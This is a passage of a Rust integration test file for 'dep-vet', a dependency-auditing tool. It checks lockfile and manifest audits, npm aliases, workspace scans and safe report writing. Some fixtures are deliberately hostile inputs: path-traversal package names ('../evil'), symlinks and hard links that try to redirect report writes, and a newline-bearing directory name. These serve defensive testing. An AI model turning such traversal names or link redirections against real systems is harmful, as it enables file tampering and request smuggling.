    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("package-lock.json"),
        r#"{ "lockfileVersion": 1, "dependencies": {} }"#,
    )
    .unwrap();

    binary()
        .current_dir(directory.path())
        .args(["audit", "package-lock.json"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains(
            "lockfileVersion 1 is not supported",
        ));
}

#[test]
fn audit_without_a_lockfile_is_a_tool_error() {
    let directory = tempfile::tempdir().unwrap();
    binary()
        .current_dir(directory.path())
        .args(["audit", "package-lock.json"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("no such file"));
}

#[test]
fn writing_a_human_report_to_a_file_never_embeds_ansi() {
    let repo = Repo::new();
    repo.write(
        "package-lock.json",
        &lockfile_json(&[("warn-pkg", "1.0.0")]),
    );
    let package = PackageFixture {
        scripts: r#"{"preinstall":"node before.js"}"#,
        ..PackageFixture::clean("warn-pkg")
    };
    let registry = registry_with(&[package], None);
    let written = repo.path().join("report.txt");
    registry
        .command_with(&[("NO_COLOR", ""), ("FORCE_COLOR", "1")])
        .current_dir(repo.path())
        .args([
            "audit",
            "package-lock.json",
            "-o",
            written.to_str().unwrap(),
        ])
        .assert()
        .code(1);
    let body = std::fs::read_to_string(&written).unwrap();
    assert!(
        !body.contains('\u{1b}'),
        "a file report must not carry terminal escapes: {body:?}"
    );
}

#[test]
fn a_missing_lockfile_says_no_such_file_not_unsupported_format() {
    let directory = tempfile::tempdir().unwrap();
    binary()
        .current_dir(directory.path())
        .args(["audit", "nope.lock"])
        .assert()
        .code(3)
        .stderr(
            predicate::str::contains("no such file")
                .and(predicate::str::contains("unsupported lockfile").not()),
        );
}

/// Custom packuments for manifest tests: `extra` is spliced into the version
/// document so a fixture can declare its own dependencies or scripts.
fn manifest_packument(name: &str, latest: &str, versions: &[(&str, &str)]) -> String {
    let docs: Vec<String> = versions
        .iter()
        .map(|(version, extra)| {
            format!(
                r#""{version}": {{ "scripts": {{}}, "license": "MIT", "_npmUser": {{ "name": "alice" }} {extra} }}"#
            )
        })
        .collect();
    let times: Vec<String> = versions
        .iter()
        .map(|(version, _)| format!(r#""{version}": "{}""#, days_ago(300)))
        .collect();
    format!(
        r#"{{
            "name": "{name}",
            "dist-tags": {{ "latest": "{latest}" }},
            "maintainers": [{{"name":"alice"}}],
            "repository": {{ "type": "git", "url": "https://github.com/alice/repo" }},
            "time": {{
                "created": "{created}",
                "modified": "{published}",
                {}
            }},
            "versions": {{ {} }}
        }}"#,
        times.join(","),
        docs.join(","),
        created = days_ago(800),
        published = days_ago(300)
    )
}

fn manifest_registry(packages: &[(&str, String)]) -> MockRegistry {
    let mut routes = HashMap::new();
    for (name, body) in packages {
        routes.insert(
            format!("/{}", name.replace('/', "%2F")),
            (200, body.clone()),
        );
    }
    MockRegistry::start(routes)
}

#[test]
fn a_manifest_is_not_a_lockfile_for_lock_commands() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(directory.path().join("package.json"), "{}").unwrap();
    binary()
        .current_dir(directory.path())
        .args(["lock", "package.json"])
        .assert()
        .code(3)
        .stderr(
            predicate::str::contains("manifest")
                .and(predicate::str::contains("not a lockfile"))
                .and(predicate::str::contains("dep-vet audit package.json")),
        );
    binary()
        .current_dir(directory.path())
        .args(["audit", "package.json"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("declares no dependencies"));
}

#[test]
fn audit_package_json_audits_a_manifest_without_a_lockfile() {
    let registry = manifest_registry(&[
        (
            "direct-pkg",
            manifest_packument(
                "direct-pkg",
                "1.2.0",
                &[
                    ("1.0.0", ""),
                    ("1.2.0", r#", "dependencies": {"transitive-pkg": "^1.0.0"}"#),
                ],
            ),
        ),
        (
            "transitive-pkg",
            manifest_packument("transitive-pkg", "1.0.0", &[("1.0.0", "")]),
        ),
        (
            "dev-pkg",
            manifest_packument("dev-pkg", "2.1.0", &[("2.0.5", ""), ("2.1.0", "")]),
        ),
        (
            "opt-pkg",
            manifest_packument("opt-pkg", "3.0.0", &[("3.0.0", "")]),
        ),
        (
            "peer-pkg",
            manifest_packument("peer-pkg", "4.1.0", &[("4.1.0", "")]),
        ),
    ]);
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("package.json"),
        r#"{
            "name": "app",
            "version": "1.0.0",
            "dependencies": {"direct-pkg": "^1.0.0"},
            "devDependencies": {"dev-pkg": "~2.0.0"},
            "optionalDependencies": {"opt-pkg": "^3"},
            "peerDependencies": {"peer-pkg": ">=4 <5"}
        }"#,
    )
    .unwrap();

    let human = registry
        .command()
        .current_dir(directory.path())
        .args(["audit", "package.json", "--verbose", "--no-color"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let human = String::from_utf8(human).unwrap();
    assert!(
        human.contains("manifest dependencies resolved from declared ranges"),
        "{human}"
    );
    assert!(human.contains("5 packages audited"), "{human}");
    for package in [
        "direct-pkg@1.2.0",
        "transitive-pkg@1.0.0",
        "dev-pkg@2.0.5",
        "opt-pkg@3.0.0",
        "peer-pkg@4.1.0",
    ] {
        assert!(human.contains(package), "{package} missing:\n{human}");
    }
    assert!(
        human.contains("direct-pkg@1.2.0 > transitive-pkg@1.0.0"),
        "transitive path missing:\n{human}"
    );
    assert!(human.contains("not from a lockfile"), "{human}");

    let json = registry
        .command()
        .current_dir(directory.path())
        .args(["audit", "package.json", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&json).unwrap();
    assert_eq!(value["kind"], "manifest");
    assert_eq!(value["manifest"], "package.json");
    assert_eq!(value["exit_code"], 0);
    let names: Vec<&str> = value["packages"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|package| package["name"].as_str())
        .collect();
    assert_eq!(
        names,
        vec![
            "dev-pkg",
            "direct-pkg",
            "opt-pkg",
            "peer-pkg",
            "transitive-pkg"
        ]
    );
    assert!(
        value["notes"][0]
            .as_str()
            .unwrap()
            .contains("not from a lockfile")
    );
}

#[test]
fn manifest_audit_treats_an_empty_range_as_wildcard() {
    let registry = manifest_registry(&[(
        "left-pad",
        manifest_packument("left-pad", "1.3.0", &[("1.2.0", ""), ("1.3.0", "")]),
    )]);
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("package.json"),
        r#"{"dependencies":{"left-pad":""}}"#,
    )
    .unwrap();

    let output = registry
        .command()
        .current_dir(directory.path())
        .args(["audit", "package.json", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["kind"], "manifest");
    assert_eq!(value["packages"][0]["name"], "left-pad");
    assert_eq!(value["packages"][0]["version"], "1.3.0");
    assert!(
        value["errors"].as_array().unwrap().is_empty(),
        "an empty range must not be reported unresolved: {value}"
    );
}

#[test]
fn manifest_audit_flags_a_dependency_and_reports_unresolved_specs() {
    let package = PackageFixture {
        scripts: r#"{"postinstall":"node setup.js"}"#,
        ..PackageFixture::clean("manifest-risk")
    };
    let registry = registry_with(&[package], None);
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("package.json"),
        r#"{
            "dependencies": {
                "manifest-risk": "^1.0.0",
                "local-dep": "file:../local",
                "missing-dep": "^9"
            }
        }"#,
    )
    .unwrap();

    let output = registry
        .command()
        .current_dir(directory.path())
        .args(["audit", "package.json", "--json"])
        .assert()
        .code(3)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["kind"], "manifest");
    assert_eq!(value["exit_code"], 3);
    let packages = value["packages"].as_array().unwrap();
    assert_eq!(packages.len(), 1);
    assert_eq!(packages[0]["name"], "manifest-risk");
    assert!(
        packages[0]["findings"]
            .as_array()
            .unwrap()
            .iter()
            .any(|finding| finding["id"] == "install-scripts"),
        "{value}"
    );
    let errors = value["errors"].as_array().unwrap();
    assert_eq!(errors.len(), 2, "{value}");
    let rendered = serde_json::to_string(&value["errors"]).unwrap();
    assert!(rendered.contains("local-dep@file:../local"), "{rendered}");
    assert!(
        rendered.contains("cannot be resolved from the registry"),
        "{rendered}"
    );
    assert!(rendered.contains("missing-dep@^9"), "{rendered}");

    let human = registry
        .command()
        .current_dir(directory.path())
        .args(["audit", "package.json", "--no-color"])
        .assert()
        .code(3)
        .get_output()
        .stdout
        .clone();
    let human = String::from_utf8(human).unwrap();
    assert!(human.contains("could not check 2 package"), "{human}");
    assert!(human.contains("this report is incomplete"), "{human}");
    assert!(human.contains("local-dep@file:../local"), "{human}");
}

#[test]
fn manifest_audit_reports_invalid_names_and_unmatched_ranges() {
    let registry = manifest_registry(&[(
        "only-one",
        manifest_packument("only-one", "1.0.0", &[("1.0.0", "")]),
    )]);
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("package.json"),
        r#"{
            "dependencies": {
                "only-one": "^2.0.0",
                "../evil": "^1.0.0"
            }
        }"#,
    )
    .unwrap();

    let output = registry
        .command()
        .current_dir(directory.path())
        .args(["audit", "package.json", "--json"])
        .assert()
        .code(3)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["kind"], "manifest");
    assert_eq!(value["exit_code"], 3);
    assert!(value["packages"].as_array().unwrap().is_empty());
    let errors = serde_json::to_string(&value["errors"]).unwrap();
    assert!(errors.contains("only-one@^2.0.0"), "{errors}");
    assert!(
        errors.contains("no published version matches this range"),
        "{errors}"
    );
    assert!(errors.contains("../evil@^1.0.0"), "{errors}");
    assert!(errors.contains("invalid package name"), "{errors}");
    let paths: Vec<String> = registry
        .requests
        .lock()
        .unwrap()
        .iter()
        .map(|request| request.path.clone())
        .collect();
    assert!(paths.iter().any(|path| path == "/only-one"), "{paths:?}");
    assert!(
        !paths.iter().any(|path| path.contains("evil")),
        "an invalid name must not become a request: {paths:?}"
    );
}

#[test]
fn manifest_audit_resolves_npm_aliases_and_reports_alias_identity() {
    let registry = manifest_registry(&[
        (
            "left-pad",
            manifest_packument("left-pad", "1.4.0", &[("1.3.0", ""), ("1.4.0", "")]),
        ),
        (
            "@scope/real",
            manifest_packument("@scope/real", "1.2.0", &[("1.2.0", "")]),
        ),
        (
            "parent",
            manifest_packument(
                "parent",
                "1.0.0",
                &[(
                    "1.0.0",
                    r#", "dependencies": {"transitive-alias": "npm:transitive-real@^2.0.0"}"#,
                )],
            ),
        ),
        (
            "transitive-real",
            manifest_packument("transitive-real", "2.1.0", &[("2.0.0", ""), ("2.1.0", "")]),
        ),
    ]);
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("package.json"),
        r#"{
            "dependencies": {
                "my-pad": "npm:left-pad@1.3.0",
                "@alias/real": "npm:@scope/real@^1.0.0",
                "parent": "^1.0.0"
            }
        }"#,
    )
    .unwrap();

    let output = registry
        .command()
        .current_dir(directory.path())
        .args(["audit", "package.json", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["kind"], "manifest");
    assert_eq!(value["exit_code"], 0);
    assert!(value["errors"].as_array().unwrap().is_empty(), "{value}");
    let packages = value["packages"].as_array().unwrap();
    let by_name = |name: &str| {
        packages
            .iter()
            .find(|package| package["name"] == name)
            .unwrap_or_else(|| panic!("missing package {name}: {value}"))
    };
    let left_pad = by_name("left-pad");
    assert_eq!(left_pad["version"], "1.3.0");
    assert_eq!(left_pad["aliases"], serde_json::json!(["my-pad"]));
    let scoped = by_name("@scope/real");
    assert_eq!(scoped["version"], "1.2.0");
    assert_eq!(scoped["aliases"], serde_json::json!(["@alias/real"]));
    let transitive = by_name("transitive-real");
    assert_eq!(transitive["version"], "2.1.0");
    assert_eq!(
        transitive["aliases"],
        serde_json::json!(["transitive-alias"])
    );
    assert_eq!(
        transitive["dependency_paths"],
        serde_json::json!([["parent@1.0.0", "transitive-real@2.1.0"]])
    );
    assert!(packages.iter().all(|package| {
        let name = package["name"].as_str().unwrap();
        name != "my-pad" && name != "@alias/real" && name != "transitive-alias"
    }));

    let paths = registry.requests();
    for real in ["/left-pad", "/@scope%2Freal", "/parent", "/transitive-real"] {
        assert!(
            paths.iter().any(|path| path == real),
            "{real} must be fetched: {paths:?}"
        );
    }
    for alias in ["my-pad", "alias", "transitive-alias"] {
        assert!(
            paths.iter().all(|path| !path.contains(alias)),
            "alias key {alias} must never reach the registry: {paths:?}"
        );
    }

    let human = registry
        .command()
        .current_dir(directory.path())
        .args(["audit", "package.json", "--verbose", "--no-color"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let human = String::from_utf8(human).unwrap();
    assert!(human.contains("left-pad@1.3.0"), "{human}");
    assert!(human.contains("aliases"), "{human}");
    assert!(human.contains("my-pad"), "{human}");
    assert!(human.contains("@alias/real"), "{human}");
    assert!(
        human.contains("parent@1.0.0 > transitive-real@2.1.0"),
        "{human}"
    );
}

#[test]
fn manifest_audit_reports_malformed_aliases_without_fetching_them() {
    let registry = manifest_registry(&[(
        "good",
        manifest_packument("good", "1.0.0", &[("1.0.0", "")]),
    )]);
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("package.json"),
        r#"{
            "dependencies": {
                "good": "^1.0.0",
                "empty-alias": "npm:",
                "missing-range": "npm:left-pad@",
                "missing-separator": "npm:left-pad",
                "invalid-range": "npm:left-pad@^",
                "invalid-real": "npm:../evil@1.0.0"
            }
        }"#,
    )
    .unwrap();

    let output = registry
        .command()
        .current_dir(directory.path())
        .args(["audit", "package.json", "--json"])
        .assert()
        .code(3)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["exit_code"], 3);
    assert_eq!(value["packages"].as_array().unwrap().len(), 1);
    assert_eq!(value["packages"][0]["name"], "good");
    let errors = value["errors"].as_array().unwrap();
    assert_eq!(errors.len(), 5, "{errors:?}");
    let rendered = serde_json::to_string(errors).unwrap();
    for alias in [
        "empty-alias",
        "missing-range",
        "missing-separator",
        "invalid-range",
        "invalid-real",
    ] {
        assert!(rendered.contains(alias), "{alias} missing: {rendered}");
    }
    assert!(rendered.contains("invalid npm alias"), "{rendered}");

    let paths = registry.requests();
    for forbidden in ["left-pad", "evil", "empty-alias"] {
        assert!(
            paths.iter().all(|path| !path.contains(forbidden)),
            "malformed alias must not reach the registry ({forbidden}): {paths:?}"
        );
    }
}

#[test]
fn malformed_package_json_is_a_tool_error() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(directory.path().join("package.json"), "{not json").unwrap();
    binary()
        .current_dir(directory.path())
        .args(["audit", "package.json"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("package.json could not be parsed"));
}

#[test]
fn a_directory_is_a_workspace_for_audit_but_not_for_lock() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::create_dir(directory.path().join("package-lock.json")).unwrap();
    binary()
        .env("DEPVET_NO_CACHE", "1")
        .current_dir(directory.path())
        .args(["audit", "package-lock.json"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("no supported lockfiles found"));
    binary()
        .env("DEPVET_NO_CACHE", "1")
        .current_dir(directory.path())
        .args(["lock", "package-lock.json"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("is a directory, not a lockfile"));
}

#[test]
fn audit_dot_audits_every_lockfile_with_per_file_attribution() {
    let registry = registry_with(
        &[
            PackageFixture::clean("expresss"),
            PackageFixture::clean("ws-clean"),
        ],
        None,
    );
    let directory = tempfile::tempdir().unwrap();
    std::fs::create_dir_all(directory.path().join("apps/a")).unwrap();
    std::fs::create_dir_all(directory.path().join("apps/b")).unwrap();
    std::fs::create_dir_all(directory.path().join("node_modules/evil")).unwrap();
    std::fs::write(
        directory.path().join("apps/a/package-lock.json"),
        lockfile_json(&[("expresss", "1.0.0")]),
    )
    .unwrap();
    std::fs::write(
        directory.path().join("apps/b/package-lock.json"),
        lockfile_json(&[("ws-clean", "1.0.0")]),
    )
    .unwrap();
    std::fs::write(
        directory.path().join("node_modules/evil/package-lock.json"),
        lockfile_json(&[("missing-pkg", "1.0.0")]),
    )
    .unwrap();

    let output = registry
        .command()
        .current_dir(directory.path())
        .args(["audit", ".", "--json"])
        .assert()
        .code(2)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["kind"], "workspace");
    assert_eq!(value["root"], ".");
    assert_eq!(value["exit_code"], 2);
    let files = value["files"].as_array().unwrap();
    assert_eq!(files.len(), 2, "{value}");
    assert_eq!(files[0]["lockfile"], "apps/a/package-lock.json");
    assert_eq!(files[0]["exit_code"], 2);
    assert_eq!(files[0]["verdict"], "high");
    assert_eq!(files[1]["lockfile"], "apps/b/package-lock.json");
    assert_eq!(files[1]["exit_code"], 0);
    assert_eq!(files[1]["verdict"], "info");
    assert!(
        !registry
            .requests()
            .iter()
            .any(|path| path.contains("missing-pkg")),
        "node_modules must be skipped: {:?}",
        registry.requests()
    );

    let human = registry
        .command()
        .current_dir(directory.path())
        .args(["audit", ".", "--no-color"])
        .assert()
        .code(2)
        .get_output()
        .stdout
        .clone();
    let human = String::from_utf8(human).unwrap();
    assert!(human.contains(". (workspace)"), "{human}");
    assert!(human.contains("2 lockfiles audited"), "{human}");
    assert!(human.contains("apps/a/package-lock.json"), "{human}");
    assert!(human.contains("apps/b/package-lock.json"), "{human}");
    assert!(
        human.contains("--- apps/a/package-lock.json ---"),
        "{human}"
    );
    assert!(human.contains("HIGH (exit 2)"), "{human}");

    registry
        .command()
        .current_dir(directory.path())
        .args(["audit", ".", "-o", "apps/a/package-lock.json"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("refusing to overwrite"));
}

#[test]
fn workspace_discloses_skipped_directories_without_changing_the_exit_code() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::create_dir_all(directory.path().join("vendor/x")).unwrap();
    std::fs::create_dir_all(directory.path().join("node_modules/y")).unwrap();
    std::fs::create_dir_all(directory.path().join("target/empty")).unwrap();
    std::fs::write(
        directory.path().join("vendor/x/package-lock.json"),
        lockfile_json(&[]),
    )
    .unwrap();
    std::fs::write(
        directory.path().join("node_modules/y/package-lock.json"),
        lockfile_json(&[]),
    )
    .unwrap();

    let output = binary()
        .env("DEPVET_NO_CACHE", "1")
        .env("DEPVET_NO_NPMRC", "1")
        .env("DEPVET_NO_PIP_CONFIG", "1")
        .current_dir(directory.path())
        .args(["audit", ".", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["kind"], "workspace");
    assert_eq!(value["exit_code"], 0);
    assert_eq!(value["errors"].as_array().unwrap().len(), 0);
    assert_eq!(
        value["skipped_directories"],
        serde_json::json!(["node_modules", "vendor"])
    );

    let human = binary()
        .env("DEPVET_NO_CACHE", "1")
        .env("DEPVET_NO_NPMRC", "1")
        .env("DEPVET_NO_PIP_CONFIG", "1")
        .current_dir(directory.path())
        .args(["audit", ".", "--no-color"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let human = String::from_utf8(human).unwrap();
    assert!(
        human.contains("skipped directories containing lockfiles (not audited):"),
        "{human}"
    );
    assert!(
        human.contains("no lockfiles audited; skipped directories contain lockfiles"),
        "{human}"
    );
    assert!(!human.contains("no supported lockfiles found"), "{human}");
    assert!(human.contains("node_modules"), "{human}");
    assert!(human.contains("vendor"), "{human}");
    assert!(!human.contains("target"), "{human}");
}

#[test]
fn workspace_include_vendored_includes_only_vendor_and_target() {
    let directory = tempfile::tempdir().unwrap();
    for skipped in [".git", "node_modules", "target", "vendor"] {
        std::fs::create_dir_all(directory.path().join(skipped)).unwrap();
        std::fs::write(
            directory.path().join(skipped).join("package-lock.json"),
            lockfile_json(&[]),
        )
        .unwrap();
    }

    let output = binary()
        .env("DEPVET_NO_CACHE", "1")
        .env("DEPVET_NO_NPMRC", "1")
        .env("DEPVET_NO_PIP_CONFIG", "1")
        .current_dir(directory.path())
        .args(["audit", ".", "--include-vendored", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    let files: Vec<&str> = value["files"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|file| file["lockfile"].as_str())
        .collect();
    assert_eq!(
        files,
        vec!["target/package-lock.json", "vendor/package-lock.json"]
    );
    assert_eq!(
        value["skipped_directories"],
        serde_json::json!([".git", "node_modules"])
    );
}

#[test]
fn workspace_skipped_directory_overflow_notes_are_visible_end_to_end() {
    for (count, expected) in [
        (
            21,
            "1 more skipped directory contained lockfiles (not all shown)",
        ),
        (
            22,
            "2 more skipped directories contained lockfiles (not all shown)",
        ),
    ] {
        let directory = tempfile::tempdir().unwrap();
        for index in 0..count {
            let path = directory.path().join(format!("pkg{index:02}/target"));
            std::fs::create_dir_all(&path).unwrap();
            std::fs::write(path.join("package-lock.json"), lockfile_json(&[])).unwrap();
        }

        let json = binary()
            .env("DEPVET_NO_CACHE", "1")
            .env("DEPVET_NO_NPMRC", "1")
            .env("DEPVET_NO_PIP_CONFIG", "1")
            .current_dir(directory.path())
            .args(["audit", ".", "--json"])
            .assert()
            .code(0)
            .get_output()
            .stdout
            .clone();
        let value: serde_json::Value = serde_json::from_slice(&json).unwrap();
        assert_eq!(value["skipped_directories"].as_array().unwrap().len(), 20);
        let notes = serde_json::to_string(&value["notes"]).unwrap();
        assert!(notes.contains(expected), "{notes}");

        let human = binary()
            .env("DEPVET_NO_CACHE", "1")
            .env("DEPVET_NO_NPMRC", "1")
            .env("DEPVET_NO_PIP_CONFIG", "1")
            .current_dir(directory.path())
            .args(["audit", ".", "--no-color"])
            .assert()
            .code(0)
            .get_output()
            .stdout
            .clone();
        let human = String::from_utf8(human).unwrap();
        assert!(human.contains(expected), "{human}");
    }
}

#[test]
fn workspace_exit_takes_the_worst_file_and_is_not_overwritten_by_a_later_clean_one() {
    let package = PackageFixture::clean("ws-second-clean");
    let registry = registry_with(&[package], None);
    let directory = tempfile::tempdir().unwrap();
    std::fs::create_dir_all(directory.path().join("a")).unwrap();
    std::fs::create_dir_all(directory.path().join("b")).unwrap();
    std::fs::write(
        directory.path().join("a/package-lock.json"),
        lockfile_json(&[("ws-missing", "1.0.0")]),
    )
    .unwrap();
    std::fs::write(
        directory.path().join("b/package-lock.json"),
        lockfile_json(&[("ws-second-clean", "1.0.0")]),
    )
    .unwrap();

    let output = registry
        .command()
        .current_dir(directory.path())
        .args(["audit", ".", "--json"])
        .assert()
        .code(3)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["exit_code"], 3);
    assert_eq!(value["files"][0]["lockfile"], "a/package-lock.json");
    assert_eq!(value["files"][0]["exit_code"], 3);
    assert_eq!(value["files"][0]["errors"].as_array().unwrap().len(), 1);
    assert_eq!(value["files"][1]["lockfile"], "b/package-lock.json");
    assert_eq!(value["files"][1]["exit_code"], 0);
}

#[test]
fn workspace_audit_refuses_baselines_and_sarif_but_accepts_empty_roots() {
    let directory = tempfile::tempdir().unwrap();
    binary()
        .env("DEPVET_NO_CACHE", "1")
        .current_dir(directory.path())
        .args(["audit", "."])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("no supported lockfiles found"));
    binary()
        .env("DEPVET_NO_CACHE", "1")
        .current_dir(directory.path())
        .args(["audit", ".", "--format", "sarif"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("SARIF output needs one lockfile"));
    binary()
        .env("DEPVET_NO_CACHE", "1")
        .current_dir(directory.path())
        .args(["audit", ".", "--baseline", "base.json"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains(
            "baseline files apply to one lockfile",
        ));
}

#[test]
fn workspace_output_refuses_hard_links_and_replaces_destination_symlinks() {
    let directory = tempfile::tempdir().unwrap();
    let lockfile = directory.path().join("package-lock.json");
    let body = lockfile_json(&[]);
    std::fs::write(&lockfile, &body).unwrap();
    let outside = tempfile::tempdir().unwrap();
    let hard_link = outside.path().join("report.json");
    std::fs::hard_link(&lockfile, &hard_link).unwrap();

    binary()
        .env("DEPVET_NO_CACHE", "1")
        .current_dir(directory.path())
        .args(["audit", ".", "--json", "-o"])
        .arg(&hard_link)
        .assert()
        .code(3)
        .stderr(predicate::str::contains("refusing to overwrite"));
    assert_eq!(std::fs::read_to_string(&lockfile).unwrap(), body);

    #[cfg(unix)]
    {
        let target = outside.path().join("keep-me.txt");
        std::fs::write(&target, "original").unwrap();
        let link = directory.path().join("report.json");
        std::os::unix::fs::symlink(&target, &link).unwrap();
        binary()
            .env("DEPVET_NO_CACHE", "1")
            .current_dir(directory.path())
            .args(["audit", ".", "--json", "-o", "report.json"])
            .assert()
            .code(0);
        assert_eq!(
            std::fs::read_to_string(&target).unwrap(),
            "original",
            "a destination symlink must not redirect the write"
        );
        let body = std::fs::read_to_string(&link).unwrap();
        assert!(body.contains("\"kind\": \"workspace\""), "{body}");
    }
}

#[test]
#[cfg(unix)]
fn baseline_is_not_written_when_the_report_destination_is_refused() {
    let directory = tempfile::tempdir().unwrap();
    let outside = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("package-lock.json"),
        lockfile_json(&[]),
    )
    .unwrap();
    std::os::unix::fs::symlink(outside.path(), directory.path().join("reports")).unwrap();

    binary()
        .env("DEPVET_NO_CACHE", "1")
        .env("DEPVET_NO_NPMRC", "1")
        .current_dir(directory.path())
        .args([
            "audit",
            "package-lock.json",
            "--write-baseline",
            "baseline.json",
            "-o",
            "reports/out.json",
        ])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("symlinked directory"));
    assert!(
        !directory.path().join("baseline.json").exists(),
        "a refused report destination must not leave a committed baseline"
    );
}

#[test]
fn workspace_output_refuses_directories_and_read_only_destinations() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("package-lock.json"),
        lockfile_json(&[]),
    )
    .unwrap();
    let directory_target = directory.path().join("report-dir");
    std::fs::create_dir(&directory_target).unwrap();

    binary()
        .env("DEPVET_NO_CACHE", "1")
        .current_dir(directory.path())
        .args(["audit", ".", "--json", "-o", "report-dir"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("refusing to replace directory"));

    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt as _;
        let read_only = directory.path().join("read-only.json");
        std::fs::write(&read_only, "original").unwrap();
        std::fs::set_permissions(&read_only, std::fs::Permissions::from_mode(0o444)).unwrap();
        binary()
            .env("DEPVET_NO_CACHE", "1")
            .current_dir(directory.path())
            .args(["audit", ".", "--json", "-o", "read-only.json"])
            .assert()
            .code(3)
            .stderr(predicate::str::contains(
                "refusing to replace read-only report",
            ));
        assert_eq!(std::fs::read_to_string(&read_only).unwrap(), "original");
    }
}

#[test]
#[cfg(unix)]
fn workspace_output_refuses_a_symlinked_destination_ancestor() {
    let directory = tempfile::tempdir().unwrap();
    let outside = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("package-lock.json"),
        lockfile_json(&[]),
    )
    .unwrap();
    std::os::unix::fs::symlink(outside.path(), directory.path().join("reports")).unwrap();

    binary()
        .env("DEPVET_NO_CACHE", "1")
        .current_dir(directory.path())
        .args(["audit", ".", "--json", "-o", "reports/out.json"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("symlinked directory"));
    assert!(
        !outside.path().join("out.json").exists(),
        "a symlinked ancestor must not receive the report"
    );
}

#[test]
fn workspace_human_keeps_parser_notes_for_clean_files_and_escapes_control_paths() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(directory.path().join("requirements.txt"), "-r base.txt\n").unwrap();
    let output = binary()
        .env("DEPVET_NO_CACHE", "1")
        .current_dir(directory.path())
        .args(["audit", ".", "--no-color"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let human = String::from_utf8(output).unwrap();
    assert!(
        human.contains("note: -r base.txt"),
        "parser note was hidden for a clean file:\n{human}"
    );

    #[cfg(unix)]
    {
        let odd = tempfile::tempdir().unwrap();
        let weird = odd.path().join("bad\nname");
        std::fs::create_dir_all(&weird).unwrap();
        std::fs::write(weird.join("package-lock.json"), lockfile_json(&[])).unwrap();
        let output = binary()
            .env("DEPVET_NO_CACHE", "1")
            .current_dir(odd.path())
            .args(["audit", ".", "--no-color", "--verbose"])
            .assert()
            .code(0)
            .get_output()
            .stdout
            .clone();
        let human = String::from_utf8(output).unwrap();
        assert!(human.contains("bad\\nname"), "{human}");
        assert!(!human.contains("bad\nname"), "{human}");
    }
}

#[test]
fn audit_reads_cargo_lock() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("Cargo.lock"),
        r#"version = 3

[[package]]
name = "serde"
version = "1.0.229"
source = "registry+https://github.com/rust-lang/crates.io-index"
"#,
    )
    .unwrap();

    let registry = crates_registry(
        "serde",
        SERDE_CRATE,
        Some(r#"{"users":[{"login":"dtolnay"}]}"#),
    );
    let output = registry
        .command()
        .current_dir(directory.path())
        .args(["audit", "Cargo.lock", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["packages"][0]["name"], "serde");
    assert_eq!(value["packages"][0]["ecosystem"], "crates");
}

#[test]
fn audit_reads_go_mod() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("go.mod"),
        "module example.com/app\n\ngo 1.22\n\nrequire github.com/gin-gonic/gin v1.9.1\n",
    )
    .unwrap();

    let registry = go_registry(GIN_ROUTE, 200, GIN_MODULE);
    let output = registry
        .command()
        .current_dir(directory.path())
